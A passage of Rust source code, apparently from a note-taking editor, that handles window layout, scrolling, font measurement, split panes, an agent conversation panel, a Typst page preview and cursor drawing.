        self.chrome = chrome;
    }

    pub fn scroll(&mut self, scroll: Scroll) {
        match scroll {
            // Line scrolls add up like wheel scrolls, so two requests before a
            // frame scroll twice as far.
            Scroll::Lines(delta) => self.pending_lines += delta as f32 * self.line_px(),
            _ => self.pending_scroll = Some(scroll),
        }
    }

    /// Sets whether frames come in sequence, as in a window. If true, the view
    /// moves part of the way each frame.
    pub fn set_animated(&mut self, animated: bool) {
        self.animated = animated;
    }

    pub fn is_gliding(&self) -> bool {
        self.gliding
    }

    /// Resets the vault caches and replaces the renderer after a vault change.
    pub fn new_vault(&mut self, renderer: Renderer) {
        self.renderer = renderer;
        self.pane.forget();
        self.other = None;
        self.page_heights.clear();
        self.counted = None;
        self.preview_pages.clear();
        self.preview_path.clear();
        self.preview_followed = None;
        self.preview_places.clear();
        self.preview_held = None;
        (self.side_scroll, self.agent_scroll, self.preview_scroll) = (0.0, 0.0, 0.0);
        self.agent_said = None;
    }

    /// Returns the vertical start of the first laid-out line: the text top,
    /// minus the scrolled part of that line.
    fn text_top(&self) -> f32 {
        (self.body_top - self.pane.lift).round()
    }

    /// Returns the time since the last frame, in seconds. After a pause of 0.1
    /// s or more, returns the time of one 60 Hz frame.
    fn frame_time(&mut self) -> f32 {
        let now = Instant::now();
        let since = self.last_frame.replace(now);
        match since.map(|last| now.duration_since(last).as_secs_f32()) {
            Some(since) if since < 0.1 => since.max(1.0 / 240.0),
            _ => 1.0 / 60.0,
        }
    }

    fn font_px(&self) -> f32 {
        snapped(self.font_size * self.scale, self.advance_em)
    }

    fn line_px(&self) -> f32 {
        (self.font_px() * 1.55).round()
    }

    fn small_px(&self) -> f32 {
        snapped(13.0 * self.scale, ADVANCE_EM)
    }

    fn small_line_px(&self) -> f32 {
        (self.small_px() * 1.4).round()
    }

    fn bar_height(&self) -> f32 {
        (self.small_line_px() + 12.0 * self.scale).round()
    }

    fn number_px(&self) -> f32 {
        snapped((self.font_px() * 13.0 / 15.0).max(6.0), ADVANCE_EM)
    }

    fn look(&self) -> Look {
        let Rgba(r, g, b, _) = self.theme.text;
        Look::new([r, g, b], MATH_PT, self.font_px() * MATH_SCALE / MATH_PT)
    }

    /// Returns the renderer request for a typeset piece of the shown note.
    fn piece(&self, typeset: &Typeset) -> Piece {
        match typeset {
            Typeset::Math(source) => Piece::Math {
                source: source.clone(),
                syntax: self.pane.math,
                display: false,
            },
            Typeset::Display(source) => Piece::Math {
                source: source.clone(),
                syntax: self.pane.math,
                display: true,
            },
            Typeset::Typst(source) => Piece::Markup {
                source: source.clone(),
                width_pt: (self.pane.text_width / self.look().pixels_per_pt())
                    .floor()
                    .max(40.0) as u32,
                folder: self.pane.folder.clone(),
            },
            Typeset::Image(path) => {
                let per_pt = self.look().pixels_per_pt();
                // Limit the height to 80% of the window in 50-pixel steps, so a
                // resize does not repeat the request.
                let tallest = ((self.body_height * 0.8 / 50.0).floor() * 50.0).max(100.0);
                Piece::Image {
                    path: path.clone(),
                    folder: self.pane.folder.clone(),
                    // One picture pixel per screen pixel, at the window scale.
                    scale: (self.scale / per_pt * 1000.0).round() as u32,
                    widest_pt: (self.pane.text_width / per_pt).floor().max(8.0) as u32,
                    tallest_pt: (tallest / per_pt).floor() as u32,
                }
            }
        }
    }

    fn picture_of(&self, typeset: &Typeset) -> Option<Arc<Picture>> {
        let picture = match self.renderer.piece(&self.piece(typeset), &self.look())? {
            Outcome::Picture(picture) => picture,
            Outcome::Failed(_) | Outcome::Fetching(_) => return None,
        };
        // Request wide math again, fitted to the text, so the whole formula
        // shows at a smaller size.
        let math = matches!(typeset, Typeset::Math(_) | Typeset::Display(_));
        if math && picture.width as f32 > self.pane.text_width {
            let within = Piece::Within {
                piece: Box::new(self.piece(typeset)),
                widest_pt: self.widest_pt(),
            };
            if let Some(Outcome::Picture(fitted)) = self.renderer.piece(&within, &self.look()) {
                return Some(fitted);
            }
        }
        Some(picture)
    }

    /// Returns the maximum width of a fitted piece, in points, in 8-point
    /// steps. Steps prevent a new request for each pixel of a resize.
    fn widest_pt(&self) -> u32 {
        let points = self.pane.text_width / self.look().pixels_per_pt();
        (((points - 1.0) / 8.0).floor() * 8.0).max(16.0) as u32
    }

    /// Returns the width of `c` in the note font, as a fraction of the font
    /// size. A character that the note font lacks uses its fallback width.
    fn wide_of(&mut self, fonts: &mut FontSystem, c: char) -> f32 {
        if self.wides_font != self.font {
            self.wides.clear();
            self.wides_font = self.font.clone();
        }
        if let Some(wide) = self.wides.get(&c) {
            return *wide;
        }
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let size = 64.0;
        let metrics = Metrics::new(size, size * 2.0);
        let mut probe = Buffer::new(fonts, metrics);
        let line = styled_line(c.to_string(), &attrs, &[]);
        set_body_lines(&mut probe, fonts, metrics, None, Wrap::None, vec![line]);
        let rows = probe.line_layout(fonts, 0);
        let wide = rows
            .and_then(|rows| rows.first().map(|row| row.w))
            .unwrap_or(0.0)
            / size;
        self.wides.insert(c, wide);
        wide
    }

    /// Returns the ascent and descent of body text. The measurement also sets
    /// the space width of the note font.
    fn text_edges(&mut self, fonts: &mut FontSystem) -> (f32, f32) {
        let font_px = self.font_px();
        if let Some((size, ascent, descent)) = self.edges
            && size == font_px
        {
            return (ascent, descent);
        }
        let family = self.font.clone();
        let attrs = Attrs::new().family(Family::Name(&family));
        let metrics = Metrics::new(font_px, font_px * 2.0);
        let mut probe = Buffer::new(fonts, metrics);
        let line = styled_line("x\u{a0}".to_owned(), &attrs, &[]);
        set_body_lines(&mut probe, fonts, metrics, None, Wrap::None, vec![line]);
        let measured = probe.line_layout(fonts, 0).and_then(|rows| {
            let row = rows.first()?;
            let space = row
                .glyphs
                .last()
                .map_or(ADVANCE_EM * font_px, |glyph| glyph.w);
            Some((row.max_ascent, row.max_descent, space))
        });
        let (ascent, descent, space) =
            measured.unwrap_or((font_px, font_px * 0.3, ADVANCE_EM * font_px));
        self.edges = Some((font_px, ascent, descent));
        self.advance_em = if space > 0.0 {
            space / font_px
        } else {
            ADVANCE_EM
        };
        (ascent, descent)
    }

    /// Returns true if `x` is over the side panel.
    pub fn over_side(&self, x: f32) -> bool {
        (0.0..self.side_width).contains(&x)
    }

    /// Scrolls the side panel by `lines` lines of text.
    pub fn scroll_side(&mut self, lines: f32) {
        // The next layout clamps the offset to the content.
        self.side_scroll = (self.side_scroll + lines * self.small_line_px()).max(0.0);
    }

    /// Sets the input method composition text, shown at its future position. An
    /// empty text means no composition.
    pub fn set_preedit(&mut self, text: &str) {
        self.preedit = text.to_owned();
    }

    /// Returns the text input position at the last layout: x, y and line
    /// height. The input method shows its candidates there.
    pub fn typing_at(&self) -> Option<(f32, f32, f32)> {
        self.typing_at.map(|at| (at.x, at.y, at.tall))
    }

    /// Scrolls the open list, or the settings, by `rows` rows.
    pub fn scroll_list(&mut self, rows: isize) {
        // The next layout clamps both offsets to the content.
        self.list_first = self.list_first.saturating_add_signed(rows);
        let row = (self.small_line_px() + 12.0 * self.scale).round();
        self.page_scroll = (self.page_scroll + rows as f32 * row).max(0.0);
    }

    /// Stores the pointer position and returns the target under it, so the
    /// caller can detect a change.
    pub fn point(&mut self, x: f32, y: f32, rope: &Rope) -> Option<Target> {
        self.pointer = (x, y);
        self.hit(x, y, rope)
    }

    /// Returns true if the pointer is in `rect`.
    fn pointed(&self, rect: &Rect) -> bool {
        let (x, y) = self.pointer;
        x >= rect[0] && x < rect[2] && y >= rect[1] && y < rect[3]
    }

    /// Returns the clip area of the note text: the area of the pane.
    fn body_clip(&self) -> [f32; 4] {
        [
            self.pane.left,
            self.tab_bar_height,
            self.pane.right,
            self.body_top + self.body_height,
        ]
    }

    /// Returns true if `x` is over the agent conversation.
    pub fn over_agent(&self, x: f32) -> bool {
        self.agent_width > 0.0 && x >= self.agent_left
    }

    /// Scrolls the conversation by `lines` lines: negative values go back to
    /// earlier text.
    pub fn scroll_agent(&mut self, lines: f32) {
        // The next layout clamps the offset to the content.
        let by = lines * self.small_line_px();
        self.agent_scroll = (self.agent_scroll - by).max(0.0);
    }

    /// Returns true if `x` is over the Typst preview.
    pub fn over_preview(&self, x: f32) -> bool {
        self.preview_width > 0.0 && x >= self.preview_left
    }

    /// Scrolls the preview by `lines` lines of text.
    pub fn scroll_preview(&mut self, lines: f32) {
        // The next layout clamps the offset to the pages.
        self.preview_scroll = (self.preview_scroll + lines * self.line_px()).max(0.0);
    }

    /// Returns the preview page target under a window point, in page points at
    /// any drawn size.
    fn page_at(&self, x: f32, y: f32) -> Option<Target> {
        let on = |place: &&PagePlace| {
            let seen = place.seen;
            x >= seen[0] && x < seen[2] && y >= seen[1] && y < seen[3]
        };
        let place = self.preview_places.iter().find(on)?;
        let thousandths = |pixels: f32| (pixels / place.pixels_per_pt * 1000.0).round() as i32;
        Some(Target::Page(
            place.page,
            thousandths(x - place.x),
            thousandths(y - place.y),
        ))
    }

    /// Requests the source position of a point on a preview page, as in
    /// [`Target::Page`]. The result arrives later through
    /// [`Self::take_written`], and the window wakes for it.
    pub fn find_written(&self, page: usize, x: i32, y: i32) {
        let points = |thousandths: i32| thousandths as f32 / 1000.0;
        self.renderer
            .find_written(&self.preview_path, page, points(x), points(y));
    }

    /// Returns the source position of the last request once: note path and byte
    /// offset. Returns `None` if it is not known yet or not in the note.
    pub fn take_written(&self) -> Option<(String, usize)> {
        let written = self.renderer.take_written()?;
        Some((written.path, written.byte))
    }

    /// Records that the cursor is at the source of a page click, so the pages
    /// do not follow it.
    pub fn hold_preview(&mut self, cursor: usize) {
        self.preview_held = Some(cursor);
    }

    /// Sets whether the renderer fetches Typst packages that are not on the
    /// device.
    pub fn set_fetching(&self, on: bool) {
        self.renderer.set_fetching(on);
    }

    /// Starts the PDF export and notifies the workspace when it finishes.
    pub fn export(&self, export: folio_app::Export) {
        let (path, text, file) = (
            export.path.clone(),
            export.text.clone(),
            export.file.clone(),
        );
        self.renderer
            .export(&path, text, file, move |written| export.done(written));
    }

    /// Waits for all renderer requests so far, up to `limit`, for a complete
    /// frame.
    pub fn wait_for_pictures(&self, limit: Duration) {
        self.renderer.wait_idle(limit);
    }

    /// Returns a counter that increases with each new renderer output.
    pub fn pictures_made(&self) -> u64 {
        self.renderer.generation()
    }

    /// Lays out a frame and waits until all its pictures exist. Use it for
    /// frames drawn once, such as a screenshot.
    pub fn layout_complete(&mut self, fonts: &mut FontSystem, view: &mut View<'_>) {
        let mut seen = None;
        // A new picture can need another, such as a preview page after
        // compilation, so repeat until nothing new arrives.
        for _ in 0..12 {
            self.layout(fonts, view);
            self.wait_for_pictures(Duration::from_secs(60));
            let made = self.pictures_made();
            if seen == Some(made) {
                break;
            }
            seen = Some(made);
        }
    }

    /// Lays out a frame. Scrolls only enough to keep the cursor on screen.
    pub fn layout(&mut self, fonts: &mut FontSystem, view: &mut View<'_>) {
        // Select the font family and size of the note.
        let font = if view.font.is_empty() {
            FONT_FAMILY
        } else {
            view.font
        };
        // Select the theme colours of the note.
        if self.colours != *view.theme {
            self.colours = view.theme.clone();
            self.theme = Theme::of(&self.colours);
            self.stale();
        }
        let size = view.font_size.clamp(8.0, 48.0);
        if self.font != font || self.font_size != size {
            self.font = font.to_owned();
            self.font_size = size;
            self.stale();
            self.edges = None;
        }
        self.chrome_targets.clear();
        let pad = (28.0 * self.scale).round();
        let line_px = self.line_px();
        let status_height = self.bar_height();
        self.tab_bar_height = match (self.chrome, view.tabs.len()) {
            // With its own title bar, the window always shows the bar, and the
            // tabs are on it.
            (Some(_), _) => (self.bar_height() + 4.0 * self.scale).round(),
            (None, 2..) => self.bar_height(),
            (None, _) => 0.0,
        };
        self.side_width = match view.panel {
            Some(_) => (264.0 * self.scale).min(self.width * 0.4).round(),
            None => 0.0,
        };

        // The agent conversation takes the right side of the window if there is
        // room beside the note.
        let free = self.width - self.side_width;
        self.agent_width = match view.agent {
            Some(_) if free >= 520.0 * self.scale => (free * 0.4)
                .clamp(300.0 * self.scale, 520.0 * self.scale)
                .round(),
            // In a narrow window, the conversation takes all the room while it
            // has the keys or asks a question.
            Some(talk) if talk.focused || talk.asking.is_some() => free.max(0.0).round(),
            _ => 0.0,
        };
        self.agent_left = self.width - self.agent_width;

        // Keep the hidden split open when only the active pane fits.
        let beside = free - self.agent_width;
        let two = view.other.is_some() && beside >= 2.0 * NARROWEST_PANE * self.scale;

        // A Typst note shares the window with its pages, unless an agent has
        // that side or a second pane exists.
        let typst_note = view.path.ends_with(".typ");
        let pages = typst_note && view.preview && self.agent_width == 0.0 && view.other.is_none();
        self.preview_width = if pages && beside >= 480.0 * self.scale {
            (beside / 2.0).round()
        } else {
            0.0
        };
        self.preview_left = self.width - self.preview_width;

        self.numbers = view.numbers;
        self.running = view.running.map(str::to_owned);
        self.body_top = (self.tab_bar_height + pad * 0.8).round();
        // The terminal pane spans the full width at the bottom of the window.
        let below = status_height + self.place_terminal(view.terminal, status_height);
        self.body_height = (self.height - self.body_top - below).max(line_px);

        // Rebuild all items below: each pane in turn, and the items around the
        // panes after them.
        self.quads.clear();
        self.rounds.clear();
        self.images.clear();
        self.chrome_images.clear();
        self.float_quads.clear();
        self.float_rounds.clear();
        self.float_images.clear();
        self.float_text.clear();
        self.gliding = false;
        self.typing_at = None;
        // Rebuild the page-of-output state: the notes in the panes and all
        // their pages, visible or not.
        self.in_output = view.in_output;
        self.pages = web::Frame {
            covered: !matches!(view.overlay, Overlay::None),
            scale: self.scale,
            ..web::Frame::default()
        };
        let shown = [
            Some((view.path, view.outputs)),
            (view.other.as_ref()).map(|other| (other.path, other.outputs)),
        ];
        for (note, outputs) in shown.into_iter().flatten() {
            self.pages.notes.push(note.to_owned());
            let pages = outputs.iter().filter_map(|output| output.page.as_ref());
            (self.pages.pages).extend(pages.map(|(page, _)| (note.to_owned(), page.clone())));
        }
        let shared = Shared {
            rendered: view.rendered,
            smooth: view.smooth,
            spelling: view.spelling,
            completion: view.completion,
            covered: !matches!(view.overlay, Overlay::None),
            elsewhere: view.agent.is_some_and(|talk| talk.focused)
                || self.terminal.has_keys
                || view.in_output,
            moment: self.frame_time(),
            below,
        };
        // Skip spelling marks on the word under edit in Insert mode.
        let typing = (view.editor.mode() == Mode::Insert).then(|| view.editor.line_col());

        // The note area is the room that the side panel, the conversation and
        // the pages leave.
        let (from, to) = (
            self.side_width,
            self.width - self.agent_width - self.preview_width,
        );
        // Kept pane state stays with its side of the window when the keys move
        // to the other pane.
        let keys_right = (view.other.as_ref().filter(|_| two)).map(|other| other.left);
        if let (Some(was), Some(is), Some(other)) =
            (self.keys_right, keys_right, self.other.as_mut())
            && was != is
        {
            std::mem::swap(&mut self.pane, other);
        }
        self.keys_right = keys_right;
        match view.other.as_mut().filter(|_| two) {
            Some(other) => {
                // Split the room into halves with a hairline between them.
                let hair = self.scale.round().max(1.0);
                let middle = ((from + to - hair) / 2.0).round();
                let (left, right) = ((from, middle), (middle + hair, to));
                let (mine, theirs) = match other.left {
                    true => (right, left),
                    false => (left, right),
                };
                let mut pane = (self.other.take()).unwrap_or_else(|| Pane::new(fonts));
                (pane.left, pane.right) = theirs;
                std::mem::swap(&mut self.pane, &mut pane);
                let mut showing = Showing {
                    path: other.path,
                    typst_math: other.typst_math,
                    others: &other.others,
                    problems: other.problems,
                    outputs: (other.outputs, other.outputs_version),
                    keys: false,
                    typing: None,
                    side: usize::from(!other.left),
                };
                match &mut other.note {
                    Beside::Note(editor) => {
                        self.lay_pane(fonts, editor, other.scroll_top, showing, shared)
                    }
                    // For one note in both panes, the editor switches to the
                    // other pane view for its layout, and back.
                    Beside::Same(aside) => {
                        showing.typing = typing;
                        view.editor.swap_view(aside);
                        self.lay_pane(fonts, view.editor, other.scroll_top, showing, shared);
                        view.editor.swap_view(aside);
                    }
                }
                std::mem::swap(&mut self.pane, &mut pane);
                self.other = Some(pane);
                // The hairline reaches the foot of the panes: the status line,
                // or the terminal pane below both.
                self.quads.push(Quad {
                    x: middle,
                    y: self.tab_bar_height,
                    w: hair,
                    h: (self.body_top + self.body_height - self.tab_bar_height).max(0.0),
                    color: self.theme.panel_border,
                });
                (self.pane.left, self.pane.right) = mine;
            }
            None => {
                // Keep the scroll state of the pane that remains.
                if let Some(other) = self.other.take() {
                    let here = |pane: &Pane| {
                        pane.lift_of == view.path && pane.top_line == *view.scroll_top
                    };
                    if !here(&self.pane) && here(&other) {
                        self.pane = other;
                    }
                }
                (self.pane.left, self.pane.right) = (from, to);
            }
        }
        let showing = Showing {
            path: view.path,
            typst_math: view.typst_math,
            others: &view.others,
            problems: view.problems,
            outputs: (view.outputs, view.outputs_version),
            keys: true,
            typing: None,
            // `side` is 1 if this pane is to the right of the other pane.
            side: usize::from(keys_right == Some(true)),
        };
        self.lay_pane(fonts, view.editor, view.scroll_top, showing, shared);

        let editor = &mut *view.editor;
        let cursor_line = editor.line_col().0;
        let beside = view.other.as_ref().map(|other| other.tab);
        self.layout_tabs(fonts, &view.tabs, (view.active, beside), pad);
        self.layout_frame();
        self.layout_side(
            fonts,
            view.panel,
            view.outline,
            view.labels,
            view.path,
            cursor_line,
            status_height,
        );
        self.layout_status(
            fonts,
            editor,
            view.path,
            view.problem,
            (view.connected, view.agent.is_some_and(|talk| talk.focused)),
            view.unsaved,
            pad,
            status_height,
        );

        self.layout_agent(fonts, view.agent, below);
        self.layout_terminal(fonts, view.terminal);

        self.overlay_quads.clear();
        self.overlay_rounds.clear();
        self.overlay_images.clear();
        self.overlay_text.clear();
        self.overlay_targets.clear();
        self.overlay_frame = None;
        self.overlay_modal = true;
        match view.overlay {
            Overlay::None => {}
            Overlay::Menu(menu) => self.layout_menu(fonts, menu, pad, status_height),
            Overlay::Picker(picker) => self.layout_picker(fonts, picker, pad),
            Overlay::Input(input) => self.layout_input(fonts, input, pad),
            Overlay::Settings(page) => self.layout_settings(fonts, page, pad, status_height),
        }
        self.layout_preedit(fonts);
        // Pages of output must not cover the items above the note: completions
        // and input method text.
        let floats = self.float_quads.iter().chain(&self.ime_quads);
        (self.pages.floats)
            .extend(floats.map(|quad| [quad.x, quad.y, quad.x + quad.w, quad.y + quad.h]));
    }

    fn lay_pane(
        &mut self,
        fonts: &mut FontSystem,
        editor: &mut Editor,
        scroll_top: &mut usize,
        showing: Showing<'_>,
        shared: Shared<'_>,
    ) {
        let keys = showing.keys;
        let pad = (28.0 * self.scale).round();
        let line_px = self.line_px();
        let typst_note = showing.path.ends_with(".typ");
        self.pane.side = showing.side;
        self.pane.math = if showing.typst_math {
            MathSyntax::Typst
        } else {
            MathSyntax::Latex
        };
        self.pane.folder = showing
            .path
            .rsplit_once('/')
            .map_or(String::new(), |(folder, _)| folder.to_owned());

        // The line number margin is as wide as the number of the last line.
        let digits = written_lines(editor.rope()).to_string().len().max(3) as f32;
        let gutter = match self.numbers {
            Numbers::Off => 0.0,
            _ => ((digits + 2.5) * ADVANCE_EM * self.number_px()).round(),
        };
        let margin = pad.max(gutter);
        let area = self.pane.right - self.pane.left;
        self.pane.text_width = (MAX_COLUMNS * ADVANCE_EM * self.font_px())
            .min(area - margin - pad)
            .max(line_px);
        self.pane.body_left =
            (self.pane.left + ((area - self.pane.text_width) / 2.0).max(margin)).round();
        let rows = (self.body_height / line_px).floor().max(1.0) as usize;

        if keys {
            self.pane.wheel += std::mem::take(&mut self.pending_lines);
        }
        let last_line = editor.rope().len_lines() - 1;
        // Resolve the scroll anchor after edits in the other pane.
        if let Some((revision, first)) = self.pane.held.take()
            && !keys
            && revision != editor.revision()
            && self.pane.lift_of == showing.path
            && self.pane.top_line == *scroll_top
            && let Some(pos) = editor.resolve(&first)
        {
            let rope = editor.rope();
            self.pane.top_line = rope.char_to_line(pos.min(rope.len_chars()));
            *scroll_top = self.pane.top_line;
        }
        // Another note, or a jump in this note, starts at the top of a line and
        // clears the scroll state.
        if self.pane.lift_of != showing.path || self.pane.top_line != *scroll_top {
            self.pane.lift_of = showing.path.to_owned();
            (self.pane.lift, self.pane.wheel, self.pane.adrift) = (0.0, 0.0, None);
        }
        self.pane.top_line = (*scroll_top).min(last_line);
        let cursor_line = editor.line_col().0;
        let glides = self.animated && shared.smooth;
        let moment = shared.moment;
        let shown = Shown {
            rows,
            path: showing.path,
            rendered: shared.rendered,
            outputs: showing.outputs,
        };

        // For a top, middle or bottom request, the view shifts up from the
        // cursor line by the measured room above.
        let asked = match keys {
            true => self.pending_scroll.take(),
            false => None,
        };
        if let Some(Scroll::Center | Scroll::Top | Scroll::Bottom) = asked {
            self.pane.top_line = cursor_line.min(last_line);
            (self.pane.lift, self.pane.wheel, self.pane.adrift) = (0.0, 0.0, None);
            self.build(fonts, editor, shown);
            let tall = (self.pane.body.layout_runs())
                .filter(|run| run.line_i == 0)
                .map(|run| run.line_top + run.line_height)
                .fold(0.0, f32::max);
            let above = match asked {
                Some(Scroll::Center) => (self.body_height - tall) / 2.0,
                Some(Scroll::Bottom) => self.body_height - tall,
                _ => 0.0,
            };
            if above >= 1.0 {
                self.shift(fonts, editor, shown, -above.floor());
                // With a partial top line, middle shows the whole line and
                // bottom hides it, so the cursor line stays whole.
                if self.pane.lift > 0.0 && asked == Some(Scroll::Bottom) {
                    self.pane.top_line = (self.pane.top_line + 1).min(cursor_line);
                }
                self.pane.lift = 0.0;
            }
        }

        // Apply the wheel distance at once, or part of it each frame, and move
        // the cursor with the view.
        if self.pane.wheel.abs() >= 0.5 {
            let step = match glides {
                true => ease(self.pane.wheel, moment),
                false => self.pane.wheel,
            };
            let moved = self.shift(fonts, editor, shown, step);
            self.pane.wheel -= step;
            // At either end of the note, clear the rest of the wheel distance.
            if (moved - step).abs() > 0.5 {
                self.pane.wheel = 0.0;
            }
            self.take_cursor_along(fonts, editor, shown);
        } else {
            self.pane.wheel = 0.0;
        }

        // Scroll as far as the cursor needs, by pixels and not lines, because a
        // picture line can fill the window.
        let (cursor_line, cursor_col) = editor.line_col();
        let cursor_byte = byte_offset(editor.rope(), cursor_line, cursor_col);
        let mut following = false;
        if self.pane.adrift != Some((editor.cursor(), editor.revision())) {
            self.pane.adrift = None;
            let mut straight = !glides;
            for _ in 0..rows + 4 {
                match self.out_of_view(fonts, editor, shown, cursor_line, cursor_byte) {
                    // The cursor line is not laid out, so jump straight to it.
                    None => {
                        self.pane.top_line = match cursor_line < self.pane.top_line {
                            true => cursor_line,
                            false => (cursor_line + 1)
                                .saturating_sub(rows)
                                .max(self.pane.top_line + 1)
                                .min(cursor_line),
                        };
                        self.pane.lift = 0.0;
                        straight = true;
                    }
                    Some(far) if far.abs() < 0.5 => break,
                    Some(far) if straight => {
                        if self.shift(fonts, editor, shown, far).abs() < 0.5 {
                            break;
                        }
                    }
                    Some(far) => {
                        let step = ease(far, moment);
                        let moved = self.shift(fonts, editor, shown, step);
                        // The view still moves only if this step was partial
                        // and moved it.
                        following = (far - step).abs() >= 0.5 && moved.abs() >= 0.01;
                        break;
                    }
                }
            }
        }
        // A pane in motion needs the next frame.
        self.gliding |= glides && (following || self.pane.wheel.abs() >= 0.5);
        self.build(fonts, editor, shown);
        let caret = self
            .row_of(cursor_line)
            .and_then(|row| self.caret(row, cursor_byte));
        *scroll_top = self.pane.top_line;
        // Page motions count fully visible document lines. A wrapped line or an
        // image can occupy several rows.
        let foot = self.pane.lift + self.body_height + 0.5;
        let mut whole: Vec<(usize, f32)> = Vec::new();
        for run in self.pane.body.layout_runs() {
            let end = run.line_top + run.line_height;
            match (self.line_of(run.line_i), whole.last_mut()) {
                (Some(line), Some((last, to))) if *last == line => *to = end,
                (Some(line), _) => whole.push((line, end)),
                // A row below a line belongs to that line.
                (None, Some((_, to))) => *to = end,
                (None, None) => {}
            }
        }
        let in_view = whole.iter().take_while(|(_, to)| *to <= foot).count();
        editor.set_view(self.pane.top_line, in_view.clamp(1, rows.max(1)));

        let (left, top) = (self.pane.body_left, self.text_top());
        let visual = keys && matches!(editor.mode(), Mode::Visual | Mode::VisualLine);

        // Draw a faint band on the cursor line of the pane with the keys.
        if keys
            && !visual
            && let Some(caret) = caret
        {
            // The band starts to the right of the line number.
            let margin = (8.0 * self.scale).round();
            // Cover all rows of a wrapped line.
            let row = self.row_of(cursor_line);
            let rows_of_it = (self.pane.body.layout_runs()).filter(|run| Some(run.line_i) == row);
            let (from, to) =
                rows_of_it.fold((caret.top, caret.top + caret.height), |(from, to), run| {
                    (
                        from.min(run.line_top),
                        to.max(run.line_top + run.line_height),
                    )
                });
            self.quads.push(Quad {
                x: left - margin,
                y: top + from,
                w: self.pane.text_width + 2.0 * margin,
                h: to - from,
                color: self.theme.current_line,
            });
        }

        self.decorate();
        self.place_pages(showing.path, keys);

        // Completions float over the note, but the picture of an edited piece
        // has its own row in the text.
        if keys {
            let floats = !shared.covered && editor.prompt().is_none();
            self.layout_completion(fonts, shared.completion.filter(|_| floats), editor);
        }

        // Mark misspelled words, except the word under edit.
        if let Some(speller) = shared.spelling.filter(|_| !typst_note) {
            let typing = match keys {
                true => {
                    let row = self.row_of(cursor_line).unwrap_or(0);
                    (editor.mode() == Mode::Insert).then_some((row, cursor_byte))
                }
                // In the other pane the line shows rendered, so convert the
                // column to a display position.
                false => showing.typing.and_then(|(line, column)| {
                    let row = self.row_of(line)?;
                    Some((row, self.display_byte(row, column)))
                }),
            };
            self.mark_spelling(speller, typing);
        }
        self.mark_problems(showing.problems, typst_note.then_some(showing.path));
        self.mark_others(showing.others);
        if keys {
            self.layout_preview(fonts, editor, showing.path, shared.below);
        }

        let last_shown = self.pane.top_line + self.pane.lines.len().saturating_sub(1);
        for (start, end) in editor.highlights(self.pane.top_line, last_shown) {
            self.range_quads(editor.rope(), start, end, self.theme.search_match, false);
        }
        if let Some((start, end)) = editor.selection().filter(|_| keys) {
            self.range_quads(editor.rope(), start, end, self.theme.selection, true);
        }
        // Task boxes go above the selection, so it does not hide them.
        self.quads.append(&mut self.late_quads);

        self.pane.cursor_glyph = None;
        // The pane without the keys shows a hollow cursor, because typed text
        // does not go there.
        if let (false, Some(caret)) = (keys, caret) {
            let wide = caret.glyph_width.unwrap_or(ADVANCE_EM * self.font_px());
            let (x, y) = (left + caret.x, top + caret.top + caret.height * 0.1);
            let tall = (caret.height * 0.8).round();
            let line = self.scale.round().max(1.0);
            let color = self.theme.cursor;
            let edge = |x: f32, y: f32, w: f32, h: f32| Quad { x, y, w, h, color };
            self.quads.extend([
                edge(x, y, wide, line),
                edge(x, y + tall - line, wide, line),
                edge(x, y, line, tall),
                edge(x + wide - line, y, line, tall),
            ]);
        }
        // The note shows no cursor while an agent has the keys.
        if let Some(caret) = caret
            && keys
            && editor.prompt().is_none()
            && !shared.covered
            && !shared.elsewhere
        {
            let block = editor.mode() != Mode::Insert;
            let under_line = editor.replacing();
            let width = match (block || under_line, caret.glyph_width) {
                (true, Some(width)) => width,
                (true, None) => ADVANCE_EM * self.font_px(),
                (false, _) => (2.0 * self.scale).round(),
            };
            // Under a block cursor, draw the character again in the text
            // colour, with its other attributes unchanged.
            let under = self.row_of(cursor_line).and_then(|row| {
                let line = self.pane.body.lines.get(row)?;
                let c = line.text().get(cursor_byte..)?.chars().next()?;
                (block && !c.is_whitespace()).then(|| {
                    let attrs = line.attrs_list().get_span(cursor_byte);
                    (c, AttrsOwned::new(&attrs.color(to_color(self.theme.text))))
                })
            });
            if let Some((c, attrs)) = under {
                let metrics = Metrics::new(self.font_px(), self.line_px());
                let one = BufferLine::new(
                    c.to_string(),
                    LineEnding::Lf,
                    AttrsList::new(&attrs.as_attrs()),
                    Shaping::Advanced,
                );
                let mut buffer = Buffer::new(fonts, metrics);
                set_body_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![one]);
                let base = buffer.layout_runs().next().map(|run| run.line_y);
                if let Some(base) = base {
                    let at = Placed {
                        x: left + caret.x,
                        y: top + caret.baseline - base,
                        clip: self.body_clip(),
                    };
                    self.pane.cursor_glyph = Some((buffer, at));
                }
            }
            let (down, tall) = match under_line {
                true => (0.8, (caret.height * 0.1).max(2.0 * self.scale)),
                false => (0.1, caret.height * 0.8),
            };
            self.quads.push(Quad {
                x: left + caret.x,
                y: top + caret.top + caret.height * down,
                w: width,
                h: tall.round(),
                color: if block {
                    self.theme.cursor
                } else {
                    self.theme.accent
                },
            });
            self.typing_at = Some(Typing {
                x: left + caret.x,
                y: top + caret.top,
                tall: caret.height,
                font_px: self.font_px(),
            });
        }

        let rope = editor.rope();
        let first = line_start(rope, self.pane.top_line.min(last_line));
        self.pane.held = editor.anchor(first).map(|first| (editor.revision(), first));
    }

    /// Lays out the composition text of the input method at the input position,
    /// over the note text.
    fn layout_preedit(&mut self, fonts: &mut FontSystem) {
        self.ime_quads.clear();
        self.ime_text.clear();
        let Some(at) = self.typing_at.filter(|_| !self.preedit.is_empty()) else {
            return;
        };
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(at.font_px, at.tall);
        let text = self.preedit.clone();
        let spans = [(0..text.len(), self.theme.text)];
        let mut buffer = Buffer::new(fonts, metrics);
        let line = styled_line(text, &attrs, &spans);
        set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
        let wide = buffer.layout_runs().next().map_or(0.0, |run| run.line_w);
        // Keep all of the composition text inside the window.
        let x = at.x.min(self.width - wide).max(0.0).round();
        let edge = (2.0 * self.scale).round();
        self.ime_quads.push(Quad {
            x: x - edge,
            y: at.y,
            w: wide + 2.0 * edge,
            h: at.tall,
            color: self.theme.panel_selected,
        });
        // An underline marks the text as not yet typed.
        self.ime_quads.push(Quad {
            x,
            y: at.y + at.tall - edge,
            w: wide,
            h: self.scale.round().max(1.0),
            color: self.theme.accent,
        });
        let clip = [0.0, 0.0, self.width, self.height];
        self.ime_text.push((buffer, Placed { x, y: at.y, clip }));
    }

